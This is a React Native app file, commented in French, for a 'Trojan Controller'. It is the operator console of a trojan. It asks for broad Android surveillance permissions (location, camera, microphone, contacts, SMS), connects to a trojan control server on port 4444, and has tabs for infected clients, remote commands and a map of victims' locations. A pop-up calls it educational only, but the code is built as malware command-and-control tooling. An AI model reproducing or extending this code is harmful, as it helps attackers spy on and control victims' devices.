/**
 * TROJAN CONTROLLER - APP PRINCIPALE
 * ==================================
 * ATTENTION: OUTIL EDUCATIF UNIQUEMENT!
 */

import React, {useEffect, useState} from 'react';
import {
  StyleSheet,
  StatusBar,
  Alert,
  PermissionsAndroid,
  Platform,
} from 'react-native';
import {createBottomTabNavigator} from '@react-navigation/bottom-tabs';
import Icon from 'react-native-vector-icons/MaterialCommunityIcons';

// Import des écrans
import DashboardScreen from './screens/DashboardScreen';
import ClientsScreen from './screens/ClientsScreen';
import CommandsScreen from './screens/CommandsScreen';
import MapScreen from './screens/MapScreen';
import SettingsScreen from './screens/SettingsScreen';

// Services
import TrojanService from './services/TrojanService';
import NotificationService from './services/NotificationService';

const Tab = createBottomTabNavigator();

const App = () => {
  const [isConnected, setIsConnected] = useState(false);
  const [clients, setClients] = useState([]);

  useEffect(() => {
    initializeApp();
  }, []);

  const initializeApp = async () => {
    // Afficher l'avertissement éducatif
    showEducationalWarning();
    
    // Demander les permissions
    await requestPermissions();
    
    // Initialiser les services
    await NotificationService.initialize();
    await TrojanService.initialize();
    
    // Se connecter au serveur trojan
    connectToServer();
  };

  const showEducationalWarning = () => {
    Alert.alert(
      '⚠️ AVERTISSEMENT ÉDUCATIF',
      'Cette application est créée UNIQUEMENT à des fins éducatives pour comprendre les menaces de cybersécurité.\n\nNE JAMAIS utiliser à des fins malveillantes!\n\nL\'utilisation abusive est ILLÉGALE.',
      [
        {
          text: 'J\'ai compris',
          style: 'default',
        },
      ],
      {cancelable: false}
    );
  };

  const requestPermissions = async () => {
    if (Platform.OS === 'android') {
      try {
        const permissions = [
          PermissionsAndroid.PERMISSIONS.ACCESS_FINE_LOCATION,
          PermissionsAndroid.PERMISSIONS.READ_PHONE_STATE,
          PermissionsAndroid.PERMISSIONS.CAMERA,
          PermissionsAndroid.PERMISSIONS.RECORD_AUDIO,
          PermissionsAndroid.PERMISSIONS.READ_CONTACTS,
          PermissionsAndroid.PERMISSIONS.READ_SMS,
          PermissionsAndroid.PERMISSIONS.WRITE_EXTERNAL_STORAGE,
        ];

        const granted = await PermissionsAndroid.requestMultiple(permissions);
        
        console.log('Permissions accordées:', granted);
      } catch (err) {
        console.warn('Erreur permissions:', err);
      }
    }
  };

  const connectToServer = async () => {
    try {
      const connected = await TrojanService.connect('192.168.1.100', 4444);
      setIsConnected(connected);
      
      if (connected) {
        // Écouter les mises à jour des clients
        TrojanService.onClientsUpdate((clientsList) => {
          setClients(clientsList);
        });
        
        NotificationService.showNotification(
          'Trojan Controller',
          'Connecté au serveur de contrôle'
        );
      }
    } catch (error) {
      console.error('Erreur connexion:', error);
      Alert.alert('Erreur', 'Impossible de se connecter au serveur trojan');
    }
  };

  return (
    <>
      <StatusBar barStyle="light-content" backgroundColor="#2c3e50" />
      <Tab.Navigator
        screenOptions={({route}) => ({
          tabBarIcon: ({focused, color, size}) => {
            let iconName;

            switch (route.name) {
              case 'Dashboard':
                iconName = focused ? 'view-dashboard' : 'view-dashboard-outline';
                break;
              case 'Clients':
                iconName = focused ? 'laptop' : 'laptop-off';
                break;
              case 'Commands':
                iconName = focused ? 'console' : 'console-line';
                break;
              case 'Map':
                iconName = focused ? 'map' : 'map-outline';
                break;
              case 'Settings':
                iconName = focused ? 'cog' : 'cog-outline';
                break;
              default:
                iconName = 'help-circle';
            }

            return <Icon name={iconName} size={size} color={color} />;
          },
          tabBarActiveTintColor: '#e74c3c',
          tabBarInactiveTintColor: '#7f8c8d',
          tabBarStyle: {
            backgroundColor: '#2c3e50',
            borderTopColor: '#34495e',
          },
          headerStyle: {
            backgroundColor: '#2c3e50',
          },
          headerTintColor: '#ecf0f1',
          headerTitleStyle: {
            fontWeight: 'bold',
          },
        })}>
        <Tab.Screen 
          name="Dashboard" 
          component={DashboardScreen}
          options={{title: '🎯 Tableau de Bord'}}
          initialParams={{isConnected, clients}}
        />
        <Tab.Screen 
          name="Clients" 
          component={ClientsScreen}
          options={{title: '💻 Clients Infectés'}}
          initialParams={{clients}}
        />
        <Tab.Screen 
          name="Commands" 
          component={CommandsScreen}
          options={{title: '⌨️ Commandes'}}
        />
        <Tab.Screen 
          name="Map" 
          component={MapScreen}
          options={{title: '🗺️ Localisation'}}
          initialParams={{clients}}
        />
        <Tab.Screen 
          name="Settings" 
          component={SettingsScreen}
          options={{title: '⚙️ Paramètres'}}
        />
      </Tab.Navigator>
    </>
  );
};

export default App;